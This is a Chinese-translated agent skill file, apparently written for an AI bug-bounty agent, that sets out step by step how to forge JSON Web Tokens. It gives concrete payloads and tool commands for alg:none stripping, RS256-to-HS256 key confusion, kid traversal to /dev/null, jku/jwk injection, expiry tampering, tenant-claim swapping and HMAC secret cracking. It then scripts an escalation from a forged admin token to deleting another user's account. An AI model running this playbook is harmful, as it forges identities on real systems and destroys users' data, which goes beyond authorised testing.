---
name: hunt-jwt-crypto
description: "Hunt JWT cryptographic failures — alg:none signature-stripping and RS256→HS256 key-confusion that let an attacker forge a token for any identity (e.g. an admin) without knowing a secret. Use when the app authenticates with a JSON Web Token (an `eyJ...` Bearer token in the Authorization header, a cookie, or a login response). This skill OWNS JWT signature/crypto forgery (alg:none, key confusion, kid/jku header injection); hunt-ato covers JWT as one ATO path, hunt-auth-bypass covers SSO/SAML token trust, hunt-api-misconfig covers non-crypto JWT handling. Critical when a forged token grants access to another user's data or an admin-only endpoint."
report_count: 6
sources: hackerone_public
---

> 仅供文档查阅的简体中文译本，不是运行时提示词，请勿复制回 skills/ 或 commands/ 目录。英文原文：[skills/hunt-jwt-crypto/SKILL.md](../../../../skills/hunt-jwt-crypto/SKILL.md)

# HUNT-JWT-CRYPTO — 可伪造的 JSON Web Token（A04 加密失败）

## 什么才真正值钱

JWT 是 `header.payload.signature`，每一部分都是 base64url。签名是唯一阻止你修改
payload（你的身份/角色）并重放它的东西。当验证器可以被诱骗接受你伪造的 token 时，
它才值 **High/Critical**——这样你无需对方的密钥就能成为另一个用户或管理员。

验证器有两类经典且通用的缺陷：

- **`alg:none`** — 验证器信任 token 自身的 `alg` 头。设
  `alg:"none"`，去掉签名，修改 payload（例如 `role:"admin"`、
  另一个用户的 `id`/`email`）。有缺陷的验证器会跳过签名检查。
- **RS256 → HS256 密钥混淆** — token 由 RS256（非对称）签名。RSA
  **公钥**按定义就是公开的。如果验证器允许你选择 HS256，它会用那把公钥作为
  HMAC _密钥_——而你也知道它。用 HS256 和该公钥对修改后的 payload 签名，
  它就会通过验证。

## 侦察——这个应用是基于 JWT 的吗？

```
Login/token responses containing  "token":"eyJ..."   or  Set-Cookie: token=eyJ...
Authorization: Bearer eyJ...    on authenticated requests
A JWKS / public-key endpoint:   /.well-known/jwks.json, /jwks, public-key in the JS bundle
```

解码头部（第一个部分的 base64url）。`"alg":"RS256"` → 尝试密钥混淆。
任何 alg → 总是先试 `alg:none`；它没有成本。

## 伪造 token（绝不手工编码 base64——使用 JWT 工具）

使用专门构建的工具以确保编码/签名正确：**jwt_tool**
（`jwt_tool <token> -T` 交互式篡改，`-X a` 用于 alg:none，`-X k -pk
public.pem` 用于密钥混淆）、Burp 的 **JWT Editor** 扩展，或几行
**PyJWT**。以下的每种伪造方式只给出概念和要修改的声明。

**alg:none — 成为管理员 / 另一个用户**

```
header:    {"alg":"none","typ":"JWT"}
payload:   {"data":{"id":1,"email":"admin@target.example","role":"admin"}}
signature: (empty — keep the trailing dot:  header.payload. )
```

有些验证器拒绝小写 `none`，但接受 `None`/`NONE`/`nOnE` —— 尝试大小写变体。

**RS256 → HS256 密钥混淆 — 一旦你拿到 RSA 公钥**

```
1. Obtain the server's RSA public key as PEM. Sources: /jwks.json or
   /.well-known/jwks.json (convert the JWK to PEM), a public-key file in the JS
   bundle, or recover it from two captured tokens (e.g. jwt_tool / rsa_sign2n).
2. Re-sign an EDITED payload with HS256, using that PEM as the HMAC secret:
      jwt_tool <token> -X k -pk public.pem
   payload edit:  {"sub":"administrator"}   (or role:"admin" / another user's id)
```

**kid 头注入 — 验证器从由 `kid` 命名的文件中加载 HMAC 密钥**

```
header:  {"alg":"HS256","kid":"../../../../../../../dev/null"}
secret:  ""     (contents of /dev/null = empty string → sign HS256 with an empty secret)
payload: {"sub":"administrator"}
```

遍历出密钥目录。如果密钥查找会访问数据库 / shell / URL，`kid` 也可能携带
SQLi / 命令注入 / SSRF —— 同样的思路：`kid` 是攻击者可控的，并且到达一个
危险的 sink。

**jku / x5u 头注入（RS256）— 验证器从 token 中的 URL 获取公钥**

```
1. Host a JWKS containing a public key you control, on a server the verifier can reach.
2. Set the token's `jku` (or `x5u`) header to that URL and sign the edited payload
   with YOUR matching private key.
3. If the verifier allowlists jku hosts, chain an open-redirect or SSRF-reachable
   path on the target's OWN domain so the fetch resolves to your JWKS.
```

**jwk 头自签名密钥注入（RS256）— 在 token 中嵌入攻击者可控的公钥**

```
header:  {"alg":"RS256","jwk":{"kty":"RSA","n":"<your_rsa_modulus>","e":"AQAB"}}
payload: {"sub":"administrator"}
signature: (sign with your matching private key)
```

有些验证器错误地信任头上的 `jwk`（JSON Web Key）声明并用它验证签名。生成你自己的
RSA 密钥对，把公钥嵌入 token 头，用你的私钥签名，然后发送。当验证器不验证
密钥来源或白名单时，这就能生效。

**过期 / 基于时间的声明操纵**

```
Remove "exp" (expiration) claim entirely — many validators skip the check if absent.
Or set "nbf" (not before) to the past and "exp" (expiration) to far future (e.g. year 2099).
Edit payload: {"sub":"administrator","nbf":1000000000,"exp":4102444800}
```

结合上面的任何伪造技术（alg:none、密钥混淆、jwk 注入），当验证器不执行严格
过期规则时，这会绕过基于时间的验证。

**跨租户声明注入 — 通过声明交换升级到另一个租户的数据**

```
Identify tenant-related claims in a decoded real token: "org_id", "tenant", "account_id",
"workspace_id", "customer_id". Edit the target claim to another tenant's value.
Example: {"sub":"victim@org.com","org_id":1234} → change org_id to an admin's org (e.g. 9999).
```

这是系统化的基于声明的 IDOR——如果授权逻辑信任 token 声明而不在服务端检查
所有权，你就能跨入另一个租户的资源。与 alg:none 或弱密钥攻击结合时尤其有效。

让 `payload` 的形状匹配来自应用的真实 token（先解码一个）——保留它的声明名，
只修改身份/角色。应用无法解析的 payload 会因为错误的原因失败并浪费尝试机会。

## 离线攻击——弱 HMAC 密钥破解

如果 token 是 HS256（基于 HMAC）且密钥很弱或复用了已知密码列表中的密码：

```bash
# Hashcat: mode 16500 = JWT
hashcat -a 0 -m 16500 <jwt_file> rockyou.txt

# jwt_tool: built-in wordlist cracking
jwt_tool <token> -C -d wordlist.txt
```

一旦密钥被破解，就用该密钥以 HS256 伪造任意 token（通过 jwt_tool 或 PyJWT）。

## 自动化攻击

使用专门的 JWT 攻击套件并行运行所有已知伪造模式：

```bash
# jwt_tool: auto-try alg:none, key confusion, kid injection, etc.
jwt_tool <token> -X a

# Nuclei: automated JWT vuln scanning
nuclei -u <target_url> -t jwt/ -timeout 10s
```

在 JWT 侦察早期就运行这些；它们通常比手动串联各个技术更快找到漏洞。

## 推进到管理员目标——不要停在能用的伪造上

一个能加载你自己 `/my-account` 的伪造并不是目标——它只证明伪造机制可用。
目标几乎总是**管理员**（到达管理员专属页面并执行管理员操作，例如删除用户）。
一旦任何伪造被接受，立即升级——把身份改为管理员并瞄准管理员端点。不要反复
重新伪造 `/my-account` 或重新登录；那是偏移。

固定的升级顺序（按顺序运行，不要在前面的步骤上循环）：

1. 伪造管理员身份并访问管理页面（尝试这些声明名——与解码出的真实 token
   匹配：`sub`、`role`、`isAdmin`、`username`），例如一个 HS256 token，
   `kid` 指向 `/dev/null` 且密钥为空，payload 为 `{"sub":"administrator"}`，
   发送到 `GET /admin`。
2. 当 `/admin` 返回 200（你会看到管理控件 / 删除链接），用同一个伪造 token
   执行管理操作——典型操作是删除目标用户账户，例如
   `GET /admin/delete?username=<victimuser>`（有些应用使用
   `POST /admin/delete`——阅读管理页面以获取确切的表单/动词）。

`/admin` 返回 401 意味着伪造/声明是错的——只改一个东西（kid 深度、声明名/值，
或 alg）然后重试 `/admin`。永远不要退回到裸的未认证 `GET /admin`（不带 token）——
那总是 401 并浪费精力。

## 影响证明

把伪造的 token 指向受保护/管理员端点，证明你读到了不该读到的数据：账户/用户
列表（多个用户的邮箱）、另一个用户的对象，或完成的管理员操作（删除用户的确认）。
用伪造 token 读取管理员用户列表或执行管理员操作**就是**利用。只返回你自己数据
的 200，或 401，不是证明。

## 验证纪律

- 解码并确认你发送的 token 确实携带了修改后的声明。
- 胜利在于**跨身份数据访问**，而不仅仅是一个 200。在响应中展示他人的用户数据
  （例如其他用户的邮箱）。
- `alg:none` 被拒绝（401）只说明该缺陷已被修补——在得出应用安全的结论之前
  尝试密钥混淆。
